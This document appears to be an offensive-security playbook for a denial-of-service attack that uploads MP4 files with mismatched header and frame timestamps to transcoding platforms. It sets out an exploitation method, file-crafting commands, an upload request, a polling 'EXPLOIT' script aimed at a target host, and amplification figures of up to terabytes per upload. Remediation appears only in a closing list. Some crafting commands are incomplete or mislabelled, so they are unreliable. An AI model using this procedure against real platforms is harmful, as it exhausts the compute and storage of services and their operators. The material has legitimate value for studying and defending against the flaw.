# MP4 Timestamp Manipulation — CFR Transcoding Pipeline Resource Exhaustion

## Overview

Video transcoding pipelines enforcing Constant Frame Rate (CFR) output vulnerable to resource exhaustion via crafted MP4 files with manipulated presentation timestamps. Small MP4 (4 MB) claims extremely long duration by exploiting mismatch between `timeScale` header values and actual frame timestamps. CFR conversion generates frames to fill every second of claimed duration → transcoder may produce GB-to-TB output from MB input — 20,000%+ amplification per upload.

## Indicators of Vulnerability

- Target accepts video uploads and transcodes to multiple formats/resolutions
- Transcoding pipeline enforces CFR output (converts VFR input to fixed frame rate)
- Duration pre-validation derived from MP4 metadata headers (`MOOV → TRAK → MDIA → MDHD`) not actual frame timestamps
- Upload endpoint doesn't enforce tight duration limits before queuing transcoding jobs
- Platform enters prolonged "Processing" state on crafted inputs rather than rejecting immediately
- File size limits enforced but duration limits not independently validated from frame-level data

## Exploitation Methodology

1. **Understand MP4 timestamp internals.** MP4 tracks timing through three timestamp types and `timeScale` divisor. Decoded duration calculated from frame-level data, not header metadata box.

2. **Identify timeScale mismatch opportunity.** `MDHD` box records `timeScale` and `duration`. Transcoder re-derives duration from actual Presentation Timestamps (PTS) in sample table. Mismatch between header-reported and PTS-derived duration = attack vector.

3. **Craft deceptive MP4.** Create MP4 with minimal actual frame data (few MB) but PTS values spanning extremely long duration (hours, days). Metadata box claims shorter duration to bypass coarse pre-upload validation.

4. **Upload crafted file.** Platform's metadata validation reads short duration from `MDHD` and accepts file.

5. **Transcoder consumes resources.** Pipeline recalculates duration from actual PTS values, generates frames for full claimed duration. CFR mode must produce fixed frames/second across entire timeline → output storage and compute scale linearly with claimed duration.

6. **Assess abort behavior.** Even abandoned jobs represent wasted compute and I/O.

## Example Requests and Responses

### MP4 Timestamp Internals

```
MP4 timestamps — three types:

  Decode Timestamps (DTS):          when to decode a frame
  Presentation Timestamps (PTS):    when to display a frame
  Composition Timestamps (CTS):     when to compose (PTS - DTS offset)

Duration calculation (by transcoder from frame data):
  Duration (seconds) = PTS_last / timeScale

  Example:
    timeScale = 12,000
    PTS_last  = 518,400,000,000
    Duration  = 518,400,000,000 / 12,000 = 43,200,000 seconds = 500 days
```

### MP4 Box Layout — Metadata vs. Frame Data Discrepancy

```
# Metadata box (MDHD) — what coarse pre-upload validation reads:
MOOV
  └── TRAK
        └── MDIA
              └── MDHD
                    ├── timeScale: 12000
                    └── duration:  10800     # claims 0.9 seconds — passes pre-checks

# Sample table (STTS / CTTS) — what the transcoder recalculates from:
MOOV
  └── TRAK
        └── MDIA
              └── MINF
                    └── STBL
                          ├── STTS (sample-to-time)   # actual DTS for each frame
                          └── CTTS (composition offset) # PTS values here span 500 days
```

### Crafting File — ffmpeg / mp4edit Approaches

```bash
# Option A — ffmpeg with explicit PTS injection
ffmpeg -f lavfi -i testsrc=duration=5:size=320x240:rate=1 \
       -c:v libx264 -t 5 /tmp/source.mp4

# Option B — mp4edit (GPAC / Bento4) to patch the MDHD box
mp4edit --insert moov/trak/mdia/mdhd:<patched_mdhd_binary> \
        /tmp/source.mp4 /tmp/crafted.mp4
# Keep timeScale=12000, set duration=10800 (< 1 second)
# while leaving STTS/CTTS PTS values pointing to timestamps
# orders of magnitude larger than MDHD duration implies.

# Option C — Python struct manipulation
# Parse MP4 box tree, locate MDHD, overwrite 4-byte duration field with small value
```

### CFR Amplification Math

```
Input file size:       4 MB
Header-claimed dur:    0.9 seconds     (bypasses pre-upload check)
PTS-derived duration:  3 hours         (what the transcoder acts on)

CFR output frames:
  3 hours × 3600 s/hr × 30 fps = 324,000 frames generated

Output size observed:  825 MB
Amplification ratio:   825 MB / 4 MB  = ~206×  (20,600%)

Projected for 750-day claimed duration:
  750 days × 86,400 s/day × 30 fps = 1,944,000,000 frames
  At ~2.5 KB/frame (compressed):    ~4.86 TB output per upload
```

### Upload Request (Multipart)

```http
POST /upload/video HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----Boundary7MA4YWxkTrZu0gW
Content-Length: 4194304

------Boundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="file"; filename="clip.mp4"
Content-Type: video/mp4

[crafted MP4 binary — 4 MB, PTS values span 3+ hours or longer]
------Boundary7MA4YWxkTrZu0gW--
```

```http
HTTP/1.1 202 Accepted
Content-Type: application/json

{
  "videoId": "abc123",
  "status": "processing",
  "durationSeconds": 1     // platform echo of MDHD value — confirms metadata bypass
}
```

## Validation and Impact Demonstration

### CONFIRM — Verify Duration Discrepancy

```bash
ffprobe -v quiet -print_format json -show_streams /tmp/crafted.mp4 \
  | python3 -c "
import sys, json
data = json.load(sys.stdin)
for s in data['streams']:
    print('codec:', s.get('codec_type'))
    print('duration (ffprobe):', s.get('duration'))       # PTS-derived — will be large
    print('nb_frames:', s.get('nb_frames'))                # actual frame count — tiny
"
# Confirmation: ffprobe reports duration far exceeding MDHD claim; frame count tiny
```

### EXPLOIT

```bash
VIDEO_ID=$(curl -s -X POST https://target.example.com/upload/video \
  -F "file=@/tmp/crafted.mp4" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['videoId'])")

for i in $(seq 1 60); do
  STATUS=$(curl -s "https://target.example.com/api/video/$VIDEO_ID" \
    | python3 -c "import sys,json; print(json.load(sys.stdin)['status'])")
  echo "$(date): $STATUS"
  sleep 30
done
# Expected: job remains in "processing" for extended period
```

### POC

```
Input:
  File size:       4,194,304 bytes (4 MB)
  MDHD duration:   0.9 seconds
  PTS duration:    3 hours (10,800 seconds)

Output (observed):
  Transcoded size: ~825 MB
  Amplification:   ~206× (~20,600%)

Conclusion:
  Single authenticated upload consumes transcoding compute for 3-hour video
  while consuming only upload quota of a <1-second clip.
  At 750-day PTS extreme, projected output exceeds 4 TB per upload.
```

## Key Takeaways

- File size is not reliable indicator of video duration. Platforms must derive duration from actual frame-level PTS data, not `MDHD` header metadata, before queuing transcoding jobs.
- CFR conversion is amplification mechanism: any pipeline converting VFR to CFR and trusting PTS-derived duration generates output proportional to claimed timeline regardless of how few source frames exist.
- `MDHD` duration and PTS-derived duration are independently controlled in valid MP4 container without breaking file format spec.
- Single small upload can consume terabytes of storage and hours of compute. Even platforms eventually aborting overlong jobs waste significant resources before abort threshold.
- Remediation: enforce maximum duration derived from frame data (not metadata) before dispatching transcoding job; per-job resource limits (CPU time, output size cap) enforced at worker level.
